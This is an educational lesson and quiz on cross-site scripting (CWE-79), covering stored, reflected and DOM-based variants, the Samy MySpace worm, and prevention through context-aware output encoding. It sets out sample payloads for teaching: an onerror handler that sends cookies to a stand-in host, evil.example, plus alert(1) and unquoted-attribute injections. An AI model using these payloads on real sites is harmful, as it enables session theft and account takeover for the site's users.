<!--
  Sources:
  https://cwe.mitre.org/data/definitions/79.html
  https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
  https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies#block_access_to_your_cookies (HttpOnly)
  Incident in Impact (Samy worm, MySpace, 4 October 2005):
  https://en.wikipedia.org/wiki/Samy_(computer_worm) (over one million users within about 20 hours; "but most of all, samy is my hero")
  https://samy.pl/myspace/tech.html (Samy Kamkar's own write-up: "innerHTML" filter beaten by building the word at runtime, "java\nscript" in CSS)
  https://www.usenix.org/legacy/event/usenix08/tech/full_papers/livshits/livshits_html/ (MySpace did not filter java\nscript)
  https://www.scmagazine.com/news/myspace-superworm-creator-sentenced-to-probation-community-service (guilty plea, three years' probation, 90 days of community service)
-->
# CWE-79
order: 1
name: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
short: Cross-site Scripting (XSS)
category: Injection
playground: xss

## Summary
Cross-site scripting (XSS) happens when a page includes text from a user without encoding it, so the browser reads that text as HTML or JavaScript. The browser is a very literal actor: it performs every line in the script it's handed, and it can't tell the lines you wrote from the ones an audience member slipped in.

A walk-through: a blog shows comments with `<div>` + comment + `</div>`. The attacker posts the comment `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`. The image fails to load, the error handler runs, and every reader's cookies are sent to the attacker's server. Nobody clicked anything. They just read the comments.

XSS comes in three flavours, all with the same root cause. *Stored* XSS is the example above: the payload is saved and served to everyone who views the page. *Reflected* XSS bounces it straight back from the request, such as a search page that prints "No results for `<script>…</script>`", so the attacker sends victims a crafted link. *DOM-based* XSS happens entirely in the browser, when your own JavaScript copies something like `location.hash` into `innerHTML`, without the server ever seeing the payload.

What "encoding" means depends on where the text lands. In HTML text, `<` must become `&lt;`. Inside an attribute, quotes matter. Inside a `<script>` block or a `javascript:` URL, the rules are different again. That's why "I escaped it" and "it's safe" are not the same sentence.

## Impact
The attacker's code runs inside your site, as the victim, with everything the victim can do. It can read what's on the page, send requests that carry the victim's cookies (change the email address, transfer money, add an admin), show a fake login form on your real domain, and log keystrokes. `HttpOnly` cookies stop the script from *reading* the session cookie, but not from *using* it: the attacker doesn't need to steal the car if they're already in the driver's seat.

A real incident: on 4 October 2005 Samy Kamkar posted some JavaScript to his own MySpace profile. MySpace filtered out `<script>`, the word `innerHTML` and more, so Samy hid his code in a CSS style, wrote `java` and `script` with a line break in between (which Internet Explorer still ran), and built forbidden words at runtime from pieces like `'inne' + 'rHTML'`. Anyone who viewed his profile ran the script, which added Samy as a friend, wrote "but most of all, samy is my hero" on *their* profile, and copied itself there too. Within about 20 hours over a million users had run it, and MySpace went offline to clean up. Samy later pleaded guilty and got three years' probation and 90 days of community service. The worm was harmless; the same technique carrying a password-stealing payload would not have been. It's also the best argument ever made against blocklists.

## Prevention
- Use a templating engine or framework that encodes output automatically (Jinja2, Razor, Thymeleaf, React, Vue, Angular) and don't switch it off. Treat every use of `|safe`, `Html.Raw`, `th:utext`, `dangerouslySetInnerHTML` or `v-html` as code that needs a review.
- Encode for the context where the data lands: HTML text, a *quoted* attribute, a JavaScript string, a URL. Never put user data in an unquoted attribute, directly into a `<script>` block, or into an event handler like `onclick`.
- In browser code, use `textContent`, `setAttribute` and `createElement` instead of `innerHTML`. If you really must render user-supplied HTML, run it through a maintained sanitizer such as DOMPurify.
- Check that user-supplied links start with `https://` or `http://`, so `javascript:alert(1)` can't sneak in through an `href`.
- Add defence in depth: a strict Content-Security-Policy that blocks inline scripts, and `HttpOnly`, `Secure`, `SameSite` session cookies. They limit the damage; they don't replace encoding.

## Quiz
Q: Which is the most reliable primary defence against XSS?
- [ ] Rejecting any input that contains the word `script`
- [ ] Validating the form in the browser before it's submitted
- [x] Encoding output for the context it lands in, ideally automatically through the template engine
- [ ] Serving the site over HTTPS only
> Blocklists lose: `<img src=x onerror=alert(1)>` never says "script", and Samy got past MySpace's filter by splitting words across a line break and building them at runtime. Browser-side validation is skipped by anyone who sends the request directly. HTTPS protects data on the way to the browser, not what the browser does with it. Encoding at output time neutralizes the data no matter how it got into your database.

Q: The session cookie is `HttpOnly`. An attacker finds a stored XSS on the account settings page. What can they still do?
- [x] Make requests as the victim from inside the page, such as changing the account's email address, because the browser attaches the cookie automatically
- [ ] Nothing important: without the cookie they can't act as the victim
- [ ] Only show an `alert()` box
- [ ] Read the cookie anyway through `document.cookie`
> `HttpOnly` hides the cookie from JavaScript, so `document.cookie` won't show it. But the script runs on your site, and every `fetch()` it sends carries the cookie anyway. It can change the email, reset the password through the new address and take over the account without ever seeing the session token. `alert()` is just what testers use to prove the code runs. `HttpOnly` is a good extra layer, not a fix.

Q: A template HTML-escapes `<`, `>`, `&` and quotes, and builds `<input value=` + name + `>` with no quotes around the attribute. Is `name` safe?
- [ ] Yes: with `<` and `>` escaped, the attacker can't create new tags
- [ ] Yes, because the browser never runs code from an `<input>` element
- [ ] No, but only in old versions of Internet Explorer
- [x] No: `x onfocus=alert(1) autofocus` needs none of the escaped characters, and the space ends the unquoted value and starts new attributes
> Without quotes, a space is enough to end the attribute value, so the attacker adds their own `onfocus` handler, and `autofocus` makes it fire as soon as the page loads, in every modern browser. They don't need a new tag, because the existing one now carries their code. The fix is to always quote attribute values (good template engines do this for you) and encode for the attribute context.

Q: User data was HTML-escaped and then placed inside a `<script>` block as a JavaScript string: `var name = '…';`. Is it safe?
- [ ] Yes: HTML escaping covers every part of the page
- [x] No: inside `<script>` the JavaScript parser is in charge, and HTML escaping doesn't handle everything that can break out of a JS string
- [ ] Yes, as long as the site has a Content-Security-Policy
- [ ] Yes, because the browser decodes `&#39;` back to a quote only after the script has run
> Each context has its own special characters. Inside `<script>`, HTML entities are never decoded, so they don't even display correctly, while a backslash, a line break or `</script>` can still break things, depending on the escaper. A CSP is a safety net, and a CSP that allows inline scripts (which this page needs) won't stop this at all. Pass data to scripts as JSON in a `data-` attribute or a `<script type="application/json">` block, or use a JavaScript-specific encoder.
